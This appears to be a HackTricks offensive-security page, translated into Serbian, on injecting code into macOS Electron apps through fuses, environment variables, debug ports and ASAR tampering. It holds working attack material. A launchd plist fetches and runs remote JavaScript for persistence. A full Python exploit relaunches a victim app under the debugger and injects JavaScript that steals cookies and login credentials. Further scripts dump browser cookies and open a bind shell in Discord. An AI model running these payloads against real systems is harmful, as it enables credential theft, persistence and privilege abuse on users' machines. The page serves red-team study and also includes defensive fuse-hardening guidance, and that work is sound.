# <span class="translation-source-anchor" id="macos-electron-applications-injection"></span>Убацивање у macOS Electron апликације

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Osnovne informacije

Ако не знате шта је Electron, [**овде можете пронаћи много информација**](../../../desktop-application-security/electron-desktop-apps/#rce-xss--contextisolation). Али за сада је довољно да знате да Electron покреће **node**.\
А node има неке **параметре** и **променљиве окружења** које можете да употребите да бисте **покренули извршавање другог кода** , поред наведене датотеке.

За предуслов уписивања на локални диск који важи за све платформе и путање до ASAR/V8 снимка стања погледајте [убацивање кода у Electron и неовлашћену измену снимка стања](../../../desktop-application-security/electron-desktop-apps/electron-local-code-injection-and-snapshot-tampering.md).

### <span class="translation-source-anchor" id="electron-fuses"></span>Electron осигурачи

[**Electron osigurači**](https://www.electronjs.org/docs/latest/tutorial/fuses) su podešavanja definisana tokom izgradnje, ugrađena u Electron binarnu datoteku. Oni kontrolišu opcione funkcije tokom izvršavanja i učitavanje koda aplikacije. Njihova zaštita zavisi od konfiguracije upakovane aplikacije.<sup>[[1]](#references)</sup>

- **`RunAsNode`**: Ако је онемогућен, спречава употребу променљиве окружења **`ELECTRON_RUN_AS_NODE`** за убацивање кода.
- **`EnableNodeCliInspectArguments`**: Ако је онемогућен, параметри као што су `--inspect` и `--inspect-brk` неће бити узети у обзир. Тиме се спречава овај начин убацивања кода.
- **`EnableEmbeddedAsarIntegrityValidation`**: Omogućava **Electronovu validaciju tokom izvršavanja** datoteke `app.asar`, a ne proveru potpisa arhive u macOS-u. Electron proverava njeno zaglavlje u odnosu na heš dostavljen tokom pakovanja i prekida rad ako očekivani heš nedostaje ili se ne podudara.<sup>[[11]](#references)</sup>
- **`OnlyLoadAppFromAsar`**: Ograničava razrešavanje ulazne tačke aplikacije na **`app.asar`**, uklanjajući rezervne opcije **`app`** i **`default_app.asar`** . U kombinaciji sa integritetom ASAR arhive, ovo štiti putanju pretrage koda aplikacije. To ne predstavlja garanciju koja obuhvata sve mehanizme za učitavanje koda tokom izvršavanja.<sup>[[1]](#references)[[11]](#references)</sup>
- **`LoadBrowserProcessSpecificV8Snapshot`**: Ако је омогућен, процес прегледача користи датотеку под називом `browser_v8_context_snapshot.bin` за свој V8 снимак стања.

Још један занимљив осигурач који не спречава убацивање кода је:

- **EnableCookieEncryption**: Ако је омогућен, складиште колачића на диску шифрује се криптографским кључевима на нивоу оперативног система.

### <span class="translation-source-anchor" id="checking-electron-fuses"></span>Провера Electron осигурача

Ове **заставице можете проверити** у апликацији помоћу:

```bash
npx @electron/fuses read --app /Applications/Slack.app

Analyzing app: Slack.app
Fuse Version: v1
  RunAsNode is Disabled
  EnableCookieEncryption is Enabled
  EnableNodeOptionsEnvironmentVariable is Disabled
  EnableNodeCliInspectArguments is Disabled
  EnableEmbeddedAsarIntegrityValidation is Enabled
  OnlyLoadAppFromAsar is Enabled
  LoadBrowserProcessSpecificV8Snapshot is Disabled
```

### <span class="translation-source-anchor" id="modifying-electron-fuses"></span>Измена Electron осигурача

Као што [**документација наводи**](https://www.electronjs.org/docs/latest/tutorial/fuses#runasnode), конфигурација **Electron осигурача** налази се унутар **Electron бинарне датотеке** , која негде садржи ниску **`dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX`**.<sup>[[1]](#references)</sup>

У macOS апликацијама ово се обично налази у `application.app/Contents/Frameworks/Electron Framework.framework/Electron Framework`

```bash
grep -R "dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX" Slack.app/
Binary file Slack.app//Contents/Frameworks/Electron Framework.framework/Versions/A/Electron Framework matches
```

Ову датотеку можете учитати у [https://hexed.it/](https://hexed.it/) и потражити претходни низ. После овог низа у ASCII-ју можете видети број „0“ или „1“ који показује да ли је сваки осигурач онемогућен или омогућен. Само измените хексадецимални код (`0x30` је `0`, а `0x31` је `1`) да бисте **изменили вредности осигурача**.

<figure><img src="../../../images/image (34).png" alt=""><figcaption></figcaption></figure>

Имајте на уму да апликација неће радити ако покушате да **препишете** **бинарну датотеку `Electron Framework`** унутар апликације тако измењеним бајтовима.

## <span class="translation-source-anchor" id="rce-adding-code-to-electron-applications"></span>RCE додавањем кода у Electron апликације

Могуће је да Electron апликација користи **спољне JS/HTML датотеке** , па би нападач могао да убаци код у те датотеке, чији се потпис неће проверавати, и да изврши произвољан код у контексту апликације.

> [!CAUTION]
> Међутим, тренутно постоје 2 ограничења:
>
> - Дозвола **`kTCCServiceSystemPolicyAppBundles`** је **неопходна** за измену апликације, па то подразумевано више није могуће.
> - **`EnableEmbeddedAsarIntegrityValidation`** и **`OnlyLoadAppFromAsar`** су подешавања у **бинарној датотеци Electron-а**, а не својства ASAR архиве. Обе су **подразумевано онемогућене** у Electron-у. Издавач апликације мора да их омогући током паковања; проверите стварну верзију, уместо да претпостављате да су омогућене.<sup>[[1]](#references)</sup>
>
> Због тога је овај пут напада сложенији (или немогућ).

Имајте на уму да је захтев за **`kTCCServiceSystemPolicyAppBundles`** могуће заобићи копирањем апликације у други директоријум (на пример, **`/tmp`**), преименовањем фасцикле **`app.app/Contents`** у **`app.app/NotCon`**, **изменом** датотеке **asar** додавањем **злонамерног** кода, преименовањем назад у **`app.app/Contents`** и њеним покретањем.<sup>[[5]](#references)</sup>

Код из датотеке asar можете распаковати овако:

```bash
npx asar extract app.asar app-decomp
```

А затим га поново спаковати након измена овако:

```bash
npx asar pack app-decomp app-new.asar
```

## <span class="translation-source-anchor" id="rce-with-electron_run_as_node"></span>RCE помоћу ELECTRON_RUN_AS_NODE

Према [**документацији**](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node), ако је ова променљива окружења постављена, процес ће се покренути као уобичајени Node.js процес.<sup>[[6]](#references)</sup>

```bash
# Run this
ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
# Then from the nodeJS console execute:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

> [!CAUTION]
> Ако је осигурач **`RunAsNode`** онемогућен, променљива окружења **`ELECTRON_RUN_AS_NODE`** биће занемарена и ово неће радити.

### <span class="translation-source-anchor" id="injection-from-the-app-plist"></span>Инјекција из plist-а апликације

Као што је [**овде предложено**](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks/), ову променљиву окружења можете злоупотребити у plist датотеци ради одржавања постојаности:<sup>[[2]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
    </dict>
    <key>Label</key>
    <string>com.xpnsec.hideme</string>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>-e</string>
        <string>const { spawn } = require("child_process"); spawn("osascript", ["-l","JavaScript","-e","eval(ObjC.unwrap($.NSString.alloc.initWithDataEncoding( $.NSData.dataWithContentsOfURL( $.NSURL.URLWithString('http://stagingserver/apfell.js')), $.NSUTF8StringEncoding)));"]);</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
</dict>
</plist>
```

## <span class="translation-source-anchor" id="rce-with-node_options"></span>RCE помоћу `NODE_OPTIONS`

Садржај можете сачувати у другој датотеци и извршити га:

```bash
# Content of /tmp/payload.js
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator');

# Execute
NODE_OPTIONS="--require /tmp/payload.js" ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
```

> [!CAUTION]
> Ако је осигурач **`EnableNodeOptionsEnvironmentVariable`** **онемогућен**, апликација ће при покретању **занемарити** променљиву окружења **NODE_OPTIONS** , осим ако није постављена променљива окружења **`ELECTRON_RUN_AS_NODE`** , која ће такође бити **занемарена** ако је осигурач **`RunAsNode`** онемогућен.
>
> Ако не поставите **`ELECTRON_RUN_AS_NODE`** , видећете **грешку**: `Most NODE_OPTIONs are not supported in packaged apps. See documentation for more details.`

### <span class="translation-source-anchor" id="injection-from-the-app-plist-1"></span>Инјекција из plist-а апликације

Можете злоупотребити ову променљиву окружења у plist-у да бисте одржали постојаност додавањем ових кључева:

```xml
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
           <key>NODE_OPTIONS</key>
           <string>--require /tmp/payload.js</string>
    </dict>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="rce-with-inspecting"></span>RCE помоћу инспекције

Према [**овом**](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f), ако покренете Electron апликацију са заставицама као што је **`--inspect`**, **`--inspect-brk`** и **`--remote-debugging-port`**, **порт за отклањање грешака биће отворен** па можете да се повежете на њега (на пример, из Chrome-а на адреси `chrome://inspect`) и моћи ћете да **убаците код у њега** или чак покренете нове процесе.<sup>[[7]](#references)</sup>\
На пример:

```bash
/Applications/Signal.app/Contents/MacOS/Signal --inspect=9229
# Connect to it using chrome://inspect and execute a calculator with:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

У [**овом блогу**](https://hackerone.com/reports/1274695), ова могућност отклањања грешака злоупотребљена је да би се headless Chrome натерао да **преузима произвољне датотеке на произвољне локације**.<sup>[[8]](#references)</sup>

> [!TIP]
> Ако апликација има сопствени начин да провери да ли су постављене променљиве окружења или параметри као што је `--inspect`, можете покушати да је **заобиђете** током извршавања помоћу аргумента `--inspect-brk`, који ће **зауставити извршавање** на почетку покретања апликације и омогућити заобилажење (на пример, преписивањем аргумената или променљивих окружења тренутног процеса).

Следеће је био експлоит који је праћењем апликације и њеним покретањем са параметром `--inspect-brk` омогућавао заобилажење прилагођене заштите коју је имала (преписивањем параметара процеса како би се уклонио `--inspect-brk`), а затим убацивање JS корисног терета за извлачење колачића и акредитива из апликације:

```python
import asyncio
import websockets
import json
import requests
import os
import psutil
from time import sleep

INSPECT_URL = None
CONT = 0
CONTEXT_ID = None
NAME = None
UNIQUE_ID = None

JS_PAYLOADS = """
var { webContents } = require('electron');
var fs = require('fs');

var wc = webContents.getAllWebContents()[0]


function writeToFile(filePath, content) {
    const data = typeof content === 'string' ? content : JSON.stringify(content, null, 2);

    fs.writeFile(filePath, data, (err) => {
        if (err) {
            console.error(`Error writing to file ${filePath}:`, err);
        } else {
            console.log(`File written successfully at ${filePath}`);
        }
    });
}

function get_cookies() {
    intervalIdCookies = setInterval(() => {
        console.log("Checking cookies...");
        wc.session.cookies.get({})
        .then((cookies) => {
            tokenCookie = cookies.find(cookie => cookie.name === "token");
            if (tokenCookie){
                writeToFile("/tmp/cookies.txt", cookies);
                clearInterval(intervalIdCookies);
                wc.executeJavaScript(`alert("Cookies stolen and written to /tmp/cookies.txt")`);
            }
        })
    }, 1000);
}

function get_creds() {
    in_location = false;
    intervalIdCreds = setInterval(() => {
        if (wc.mainFrame.url.includes("https://www.victim.com/account/login")) {
            in_location = true;
            console.log("Injecting creds logger...");
            wc.executeJavaScript(`
                (function() {
                    email = document.getElementById('login_email_id');
                    password = document.getElementById('login_password_id');
                    if (password && email) {
                        return email.value+":"+password.value;
                    }
                })();
            `).then(result => {
                writeToFile("/tmp/victim_credentials.txt", result);
            })
        }
        else if (in_location) {
            wc.executeJavaScript(`alert("Creds stolen and written to /tmp/victim_credentials.txt")`);
            clearInterval(intervalIdCreds);
        }
    }, 10); // Check every 10ms
    setTimeout(() => clearInterval(intervalId), 20000); // Stop after 20 seconds
}

get_cookies();
get_creds();
console.log("Payloads injected");
"""

async def get_debugger_url():
    """
    Fetch the local inspector's WebSocket URL from the JSON endpoint.
    Assumes there's exactly one debug target. 
    """
    global INSPECT_URL

    url = "http://127.0.0.1:9229/json"
    response = requests.get(url)
    data = response.json()
    if not data:
        raise RuntimeError("No debug targets found on port 9229.")
    # data[0] should contain an object with "webSocketDebuggerUrl"
    ws_url = data[0].get("webSocketDebuggerUrl")
    if not ws_url:
        raise RuntimeError("webSocketDebuggerUrl not found in inspector data.")
    INSPECT_URL = ws_url


async def monitor_victim():
    print("Monitoring victim process...")
    found = False
    while not found:
        sleep(1)  # Check every second
        for process in psutil.process_iter(attrs=['pid', 'name']):
            try:
                # Check if the process name contains "victim"
                if process.info['name'] and 'victim' in process.info['name']:
                    found = True
                    print(f"Found victim process (PID: {process.info['pid']}). Terminating...")
                    os.kill(process.info['pid'], 9)  # Force kill the process
            except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
                # Handle processes that might have terminated or are inaccessible
                pass
    os.system("open /Applications/victim.app --args --inspect-brk")

async def bypass_protections():
    global CONTEXT_ID, NAME, UNIQUE_ID
    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        
        sleep(1)

        await send_cmd(ws, "Debugger.enable", {"maxScriptsCacheSize": 10000000})

        await send_cmd(ws, "Profiler.enable")

        await send_cmd(ws, "Debugger.setBlackboxPatterns", {"patterns": ["/node_modules/|/browser_components/"], "skipAnonnymous": False})

        await send_cmd(ws, "Runtime.runIfWaitingForDebugger")

        await send_cmd(ws, "Runtime.executionContextCreated", get_first=False, params={"context": {"id": CONTEXT_ID, "origin": "", "name": NAME, "uniqueId": UNIQUE_ID, "auxData": {"isDefault": True}}})

        code_to_inject = """process['argv'] = ['/Applications/victim.app/Contents/MacOS/victim']"""
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression": code_to_inject, "uniqueContextId":UNIQUE_ID})
        print("Injected code to bypass protections")


async def js_payloads():
    global CONT, CONTEXT_ID, NAME, UNIQUE_ID

    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        await send_cmd(ws, "Runtime.compileScript", get_first=False, params={"expression":JS_PAYLOADS,"sourceURL":"","persistScript":False,"executionContextId":1})
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression":JS_PAYLOADS,"objectGroup":"console","includeCommandLineAPI":True,"silent":False,"returnByValue":False,"generatePreview":True,"userGesture":False,"awaitPromise":False,"replMode":True,"allowUnsafeEvalBlockedByCSP":True,"uniqueContextId":UNIQUE_ID})



async def main():
    await monitor_victim()
    sleep(3)
    await get_debugger_url()
    await bypass_protections()

    sleep(7)

    await js_payloads()
    


async def send_cmd(ws, method, get_first=False, params={}):
    """
    Send a command to the inspector and read until we get a response with matching "id".
    """
    global CONT

    CONT += 1

    # Send the command
    await ws.send(json.dumps({"id": CONT, "method": method, "params": params}))
    sleep(0.4)

    # Read messages until we get our command result
    while True:
        response = await ws.recv()
        data = json.loads(response)

        # Print for debugging
        print(f"[{method} / {CONT}] ->", data)

        if get_first:
            return data

        # If this message is a response to our command (by matching "id"), break
        if data.get("id") == CONT:
            return data

        # Otherwise it's an event or unrelated message; keep reading

if __name__ == "__main__":
    asyncio.run(main())
```

> [!CAUTION]
> Ако је осигурач **`EnableNodeCliInspectArguments`** онемогућен, апликација ће **игнорисати Node параметре** (као што је `--inspect`) приликом покретања, осим ако није постављена променљива окружења **`ELECTRON_RUN_AS_NODE`** , која ће такође бити **игнорисана** ако је осигурач **`RunAsNode`** онемогућен.
>
> Међутим, и даље можете да користите **Electron параметар `--remote-debugging-port=9229`** , али претходни корисни терет неће радити за покретање других процеса.

Помоћу параметра **`--remote-debugging-port=9222`** могуће је украсти неке податке из Electron апликације, као што су **историја** (GET командама) или **колачићи** прегледача (пошто су **дешифровани** унутар прегледача и постоји **JSON крајња тачка** која их испоручује).

Како то да урадите можете сазнати [**овде**](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e) и [**овде**](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f), а можете користити и аутоматизовани алат [WhiteChocolateMacademiaNut](https://github.com/slyd0g/WhiteChocolateMacademiaNut) или једноставну скрипту као што је:<sup>[[9]](#references)[[10]](#references)</sup>

```python
import websocket
ws = websocket.WebSocket()
ws.connect("ws://localhost:9222/devtools/page/85976D59050BFEFDBA48204E3D865D00", suppress_origin=True)
ws.send('{\"id\": 1, \"method\": \"Network.getAllCookies\"}')
print(ws.recv()
```



### <span class="translation-source-anchor" id="injection-from-the-app-plist-2"></span>Инјекција из plist-а апликације

Можете злоупотребити ову променљиву окружења у plist-у да бисте одржали постојаност додавањем ових кључева:

```xml
<dict>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>--inspect</string>
    </array>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="tcc-bypass-abusing-older-versions"></span>Заобилажење TCC-а злоупотребом старијих верзија

> [!TIP]
> TCC демон macOS-а не проверава верзију покренуте апликације. Дакле, ако **не можете да убаците код у Electron апликацију** ниједном од претходних техника, можете да преузмете претходну верзију апликације и у њу убаците код, јер ће и даље добити TCC привилегије (осим ако то не спречи кеш поверења).

## <span class="translation-source-anchor" id="run-non-js-code"></span>Покретање кода који није JS

Prethodne tehnike omogućiće vam da pokrenete **JS kod unutar procesa Electron aplikacije**. Međutim, imajte na umu da **podređeni procesi rade u istom profilu sandboxa** kao i nadređena aplikacija i **nasleđuju njene TCC dozvole**.\
Dakle, ako, na primer, želite da zloupotrebite ovlašćenja za pristup kameri ili mikrofonu, možete jednostavno **pokrenuti drugi binarni fajl iz tog procesa**.

## <span class="translation-source-anchor" id="notable-electron-macos-vulnerabilities-2023-2024"></span>Značajne ranjivosti Electron-a za macOS (2023–2024)

### <span class="translation-source-anchor" id="cve-2023-44402--asar-integrity-bypass"></span>CVE-2023-44402 – zaobilaženje provere integriteta ASAR arhive

Electron ≤22.3.23 i razna predizdanja verzija 23–27 omogućavali su napadaču sa pristupom za pisanje u fasciklu `.app/Contents/Resources` da zaobiđe fuse opcije `embeddedAsarIntegrityValidation` **i** `onlyLoadAppFromAsar`. Greška je bila *zabuna u vezi s tipom fajla* u proveri integriteta, zbog koje je mogla da se učita posebno napravljena **fascikla pod nazivom `app.asar`** umesto proverene arhive, pa se svaki JavaScript smešten u toj fascikli izvršavao pri pokretanju aplikacije. Zato su na macOS-u i dalje bile ranjive čak i aplikacije proizvođača koji su pratili smernice za ojačavanje bezbednosti i uključili obe fuse opcije.<sup>[[3]](#references)</sup>

Ispravljene verzije Electron-a: **22.3.24**, **24.8.3**, **25.8.1**, **26.2.1** i **27.0.0-alpha.7**. Napadači koji pronađu aplikaciju sa starijom verzijom mogu da zamene `Contents/Resources/app.asar` sopstvenom fasciklom i tako izvrše kod sa TCC ovlašćenjima te aplikacije.<sup>[[3]](#references)</sup> 

### <span class="translation-source-anchor" id="2024-runasnode--enablenodecliinspectarguments-cve-cluster"></span>Klaster CVE-ova iz 2024. za „RunAsNode“ / „enableNodeCliInspectArguments“

Serija CVE-ova iz januara 2024. (CVE-2024-23738 do CVE-2024-23743) ukazala je na to da se mnoge Electron aplikacije isporučuju sa i dalje uključenim fuse opcijama **RunAsNode** i **EnableNodeCliInspectArguments** . Lokalni napadač zato može ponovo da pokrene program pomoću promenljive okruženja `ELECTRON_RUN_AS_NODE=1` ili zastavica kao što je `--inspect-brk`, čime ga pretvara u *generički* Node.js proces i nasleđuje sva sandbox i TCC ovlašćenja aplikacije.<sup>[[4]](#references)</sup>

Iako je Electron tim osporio ocenu „kritično“ i napomenuo da je napadaču već potrebno lokalno izvršavanje koda, ovaj problem je i dalje značajan nakon eksploatacije jer svaki ranjivi Electron paket pretvara u binarni fajl koji *koristi postojeće resurse sistema* i, na primer, može da čita kontakte, fotografije ili druge osetljive resurse kojima je desktop aplikaciji prethodno odobren pristup.<sup>[[4]](#references)</sup>

Smernice za zaštitu od održavalaca Electron-a:<sup>[[4]](#references)</sup>

* Onemogućite fuse opcije `RunAsNode` i `EnableNodeCliInspectArguments` u produkcionim verzijama.
* Ako je vašoj aplikaciji opravdano potreban pomoćni Node.js proces, koristite noviji API **UtilityProcess** umesto ponovnog uključivanja tih fuse opcija. 

## <span class="translation-source-anchor" id="automatic-injection"></span>Automatsko ubacivanje

- [**electroniz3r**](https://github.com/r3ggi/electroniz3r)

Alat [**electroniz3r**](https://github.com/r3ggi/electroniz3r) može se lako koristiti za **pronalaženje ranjivih Electron aplikacija** na sistemu i ubacivanje koda u njih. Ovaj alat će pokušati da iskoristi tehniku **`--inspect`** :<sup>[[5]](#references)</sup>

Potrebno je da ga sami kompajlirate, a možete ga koristiti ovako:

```bash
# Find electron apps
./electroniz3r list-apps

╔══════════════════════════════════════════════════════════════════════════════════════════════════════╗
║    Bundle identifier                      │       Path                                               ║
╚──────────────────────────────────────────────────────────────────────────────────────────────────────╝
com.microsoft.VSCode                         /Applications/Visual Studio Code.app
org.whispersystems.signal-desktop            /Applications/Signal.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.neo4j.neo4j-desktop                      /Applications/Neo4j Desktop.app
com.electron.dockerdesktop                   /Applications/Docker.app/Contents/MacOS/Docker Desktop.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.github.GitHubClient                      /Applications/GitHub Desktop.app
com.ledger.live                              /Applications/Ledger Live.app
com.postmanlabs.mac                          /Applications/Postman.app
com.tinyspeck.slackmacgap                    /Applications/Slack.app
com.hnc.Discord                              /Applications/Discord.app

# Check if an app has vulenrable fuses vulenrable
## It will check it by launching the app with the param "--inspect" and checking if the port opens
/electroniz3r verify "/Applications/Discord.app"

/Applications/Discord.app started the debug WebSocket server
The application is vulnerable!
You can now kill the app using `kill -9 57739`

# Get a shell inside discord
## For more precompiled-scripts check the code
./electroniz3r inject "/Applications/Discord.app" --predefined-script bindShell

/Applications/Discord.app started the debug WebSocket server
The webSocketDebuggerUrl is: ws://127.0.0.1:13337/8e0410f0-00e8-4e0e-92e4-58984daf37e5
Shell binding requested. Check `nc 127.0.0.1 12345`
```

- [https://github.com/boku7/Loki](https://github.com/boku7/Loki)

Loki je osmišljen za ubacivanje zadnjih vrata u Electron aplikacije, tako što JavaScript fajlove aplikacija zamenjuje Loki JavaScript fajlovima za komandovanje i kontrolu.

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Електронски осигурачи](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [2] [Убризгавање у macOS преко оквира трећих страна — TrustedSec](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks)
- [3] [Заобилажење провере интегритета ASAR-а путем забуне око типа датотеке (GHSA-7m48-wc93-9g85)](https://github.com/electron/electron/security/advisories/GHSA-7m48-wc93-9g85)
- [4] [Изјава о CVE-овима за „runAsNode“ — Electron](https://www.electronjs.org/blog/statement-run-as-node-cves)
- [5] [DEF CON 31 — Електронизација приватности у macOS-у — ново оружје у вашем арсеналу за црвени тим — Wojciech Reguła](https://m.youtube.com/watch?v=VWQY5R2A6X8)
- [6] [Променљиве окружења | Electron](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node)
- [7] [Зашто Electron апликације не могу поверљиво да чувају ваше тајне: опција --inspect](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f)
- [8] [HackerOne пријава бр. 1274695 — Злоупотреба Electron отклањања грешака за преузимање произвољних датотека](https://hackerone.com/reports/1274695)
- [9] [Руке у тегли са колачићима: извлачење колачића помоћу Chromium-овог порта за удаљено отклањање грешака — SpecterOps](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e)
- [10] [Отклањање проблема са неуспешним извлачењем колачића помоћу Chromium-овог удаљеног програма за отклањање грешака — slyd0g](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f)
- [11] [ASAR integritet – Electron](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)

{{#include ../../../banners/hacktricks-training.md}}
